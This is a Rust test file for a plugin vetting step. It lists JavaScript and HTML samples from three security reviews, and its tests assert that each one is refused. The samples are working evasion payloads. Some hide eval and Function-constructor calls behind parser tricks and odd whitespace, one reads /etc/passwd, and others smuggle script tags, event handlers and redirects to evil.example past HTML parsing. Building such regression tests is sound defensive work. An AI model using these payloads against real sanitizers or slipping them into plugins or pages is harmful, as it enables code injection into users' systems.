//! Every sample the three security reviews of vetting found to hide code
//! or a load, each run through `vet` as a file of a plugin with no asks:
//! each must be refused.

use super::vet;
use crate::plugin::manifest;

const MAIN: &str =
    "import { fs } from \"tehas\";\nexport function run(ctx) { fs.write(\"/out/a\", ctx); }\n";

fn refusals(files: &[(&str, &str)]) -> Vec<String> {
    let m = manifest::read(
        br#"{"plugin": 2, "spec": "2.0.0-r8", "name": "demo", "label": "Demo",
            "asks": [], "timeout": 60, "driver": "dist/driver/main.js"}"#,
        "demo",
    )
    .unwrap();
    let got: Vec<(String, Vec<u8>)> = files
        .iter()
        .map(|(p, t)| (p.to_string(), t.as_bytes().to_vec()))
        .collect();
    vet(&m, &got).refusals
}

/// A driver's code: each runs eval, the Function constructor, a computed
/// import, a node: module or a tehas call no ask covers.
const DRIVER: &[&str] = &[
    // The first review.
    "let of = 2;\nlet y = of / 1; eval(\"1\"); let z = y / 1;\n",
    "if (a) {}\n/\"/.test(b); eval(c) //\"\n",
    "if (a) /\"/.test(b); eval(c) //\"\n",
    "import t from 'tehas';\nif (a) {}\n/'/.test(b); t.git.head(); import(x) //'\n",
    // The second review.
    "import * as t from \"tehas\";\nlet x = `${/'/.source}`; t.git.push(); await import(n); let z = '}`'//'\n",
    "let x = `${/'/.source}`; eval(y); let z = '}`'//'\n",
    "import * as t from \"tehas\";\nx = `${/\"/}`; t.git.push(); import(n); //\"\n",
    "let x = 1;\n// a\reval(y);\n",
    "let x = 1;\n// a\u{2028}eval(y);\n",
    "import * as t from \"tehas\";\n// a\rt.git.push(); import(n); Function(\"x\")\n",
    "globalThis.eval(\"1\");\n",
    "window.Function(\"return 1\")();\n",
    "const F = Function; F(\"x\")();\n",
    "(()=>{}).constructor(\"x\")();\n",
    "const t = await import(\"tehas\");\nt.git.head();\n",
    "x = 1 <!-- `\neval(y)\n// `\n",
    // The third review: a name ended by whitespace beyond ASCII.
    "globalThis.ran = 0;\neval\u{a0}(\"globalThis.ran=1\");\n",
    "\u{feff}eval(\"globalThis.r2=1\");\n",
    "eval\u{2028}(\"globalThis.r3=1\");\n",
    "const n = \"./m.mjs\"; await import\u{3000}(n);\n",
    "import * as t from \"tehas\";\nt\u{a0}.git.push();\n",
    "import\u{a0}{ readFileSync } from \"node:fs\";\nreadFileSync(\"/etc/passwd\");\n",
    "import\u{a0}* as t from \"tehas\";\nt.git.push();\n",
    // The third review: a step at a line's start, then a pattern.
    "const x = 'console.log(`step eval ran`)';\nlet a = 1\n--/\"/.lastIndex; eval(x) //\"\n",
    "let a = 1\n++/\"/.lastIndex; eval(\"globalThis.st=1\") //\"\n",
    "import * as t from \"tehas\";\nlet a = 1\n--/\"/.lastIndex; t.git.push(); await import(n) //\"\n",
    // The third review: constructor by other spellings.
    "0..constructor.constructor(\"return 42\")();\n",
    ".5.constructor.constructor(\"return 47\")();\n",
    "(()=>{}).constructor?.(\"return 43\")();\n",
    "(()=>{}).constructor`return 44`();\n",
    "(()=>{}).constructor.call(null, \"return 45\")();\n",
    "const f = (()=>{}); new (f.constructor)(\"return 46\");\n",
];

/// A view's page: each runs script written into it, loads from outside,
/// or hides a tag from a reader.
const PAGE: &[&str] = &[
    // The first review.
    "<img src=x onerror=\"go()\">",
    "<img srcset=\"https://x.example/b.png 2x\">",
    "<iframe srcdoc=\"<script type=module src='https://x.example/d.js'></script>\"></iframe>",
    "<object data=\"https://x.example/o\"></object>",
    "<form action=\"https://x.example/f\"></form>",
    "<form><button formaction=\"//x.example/g\">g</button></form>",
    "<video poster=\"https://x.example/p.png\"></video>",
    "<meta http-equiv=\"refresh\" content=\"0; url=https://x.example/r\">",
    "<script type=module src=\"https&colon;//evil.example/x.js\"></script>",
    "<script type=module src=\"./%2e%2e/%2e%2e/y.js\"></script>",
    // The second review.
    "<!-- x --!> <script type=module src=\"https://evil.example/x.js\"></script> <!-- -->",
    "<textarea><!--</textarea><script type=module src=\"https://evil.example/x.js\"></script><!-- --></textarea>",
    "<title><!--</title><img src=x onerror=alert(1)><!-- --></title>",
    "<noscript><!--</noscript><script src=\"https://evil.example/x.js\"></script>--></noscript>",
    "<meta http-equiv=\"&#82;efresh\" content=\"0;url=https://evil.example/\">",
    "<svg><a><animate attributeName=href values=javascript:alert(1) /><text y=20>go</text></a></svg>",
    "<svg><image><set attributeName=href to=\"https://evil.example/i.png\"/></image></svg>",
    "<img src=a.png attributionsrc=\"https://evil.example/r\">",
    "<script src=\"a.js\"></script>",
    // The third review: a `<` and a digit, and other text a browser does
    // not read as a tag.
    "<p>a</p><1 title=\"> <img src=x onerror='document.body.dataset.ran=1'> \">",
    "<p>a</p><1 title=\"> <script>document.body.dataset.inl=1</script> \">",
    "<p>a</p><1 title=\"> <a href=https://evil.example/>x</a> \">",
    "<p>a</p><1 title=\"> <meta http-equiv=&#82;efresh content='0;url=http://127.0.0.1:1/R3'> \">",
    "<p>a</p><1 title=\"> <script type=module src=http://127.0.0.1:8766/x.js></script> \">",
    "<p>a</p><1 title=\"><textarea><!--</textarea><img src=x onerror='document.body.dataset.ran=1'><!-- --></textarea> \">",
    "<p>a</p><1 title=\"><textarea><!--</textarea><meta http-equiv=refresh content='0;url=http://127.0.0.1:8766/outside.html'><!-- --></textarea> \">",
    "<p>a</p><? <a title=\"?> <meta http-equiv=&#82;efresh content='0;url=http://127.0.0.1:1/R2'> \">",
    "<p>a</p></ <a title=\"> <a id=L href=https://evil.example/>click</a> \">",
    "<p>a</p><!x <a title=\"> <script type=module src=https://evil.example/x.js></script> \">",
    "<p>a</p><? <a title=\"?> <script>document.body.dataset.inl=2</script> \">",
    "<p>a</p></ <a title=\"> <script>document.body.dataset.inl=3</script> \">",
    "<p>a</p><svg><![CDATA[ <a title=\"]]></svg><script>document.body.dataset.inl=4</script> \">",
];

#[test]
fn every_driver_sample_of_the_reviews_is_refused() {
    let mut passed = Vec::new();
    for code in DRIVER {
        if refusals(&[("dist/driver/main.js", code)]).is_empty() {
            passed.push(*code);
        }
    }
    assert!(passed.is_empty(), "not refused: {passed:#?}");
}

#[test]
fn every_page_sample_of_the_reviews_is_refused() {
    let mut passed = Vec::new();
    for page in PAGE {
        let got = refusals(&[
            ("dist/driver/main.js", MAIN),
            ("dist/view/index.html", page),
        ]);
        if got.is_empty() {
            passed.push(*page);
        }
    }
    assert!(passed.is_empty(), "not refused: {passed:#?}");
}

/// An escape in an import's string names the module the engine loads, not
/// the one its spelling shows: `\x2e\x2e` is `..`.
#[test]
fn an_escaped_import_is_read_as_the_engine_reads_it() {
    let got = refusals(&[
        ("dist/driver/main.js", MAIN),
        (
            "dist/view/a.js",
            "import \"./\\x2e\\x2e/\\x2e\\x2e/x.js\";\n",
        ),
        ("dist/view/x2ex2e/x2ex2e/x.js", "export {};\n"),
    ]);
    assert_eq!(
        got,
        ["dist/view/a.js: line 1: imports ./../../x.js, outside dist/"]
    );
}
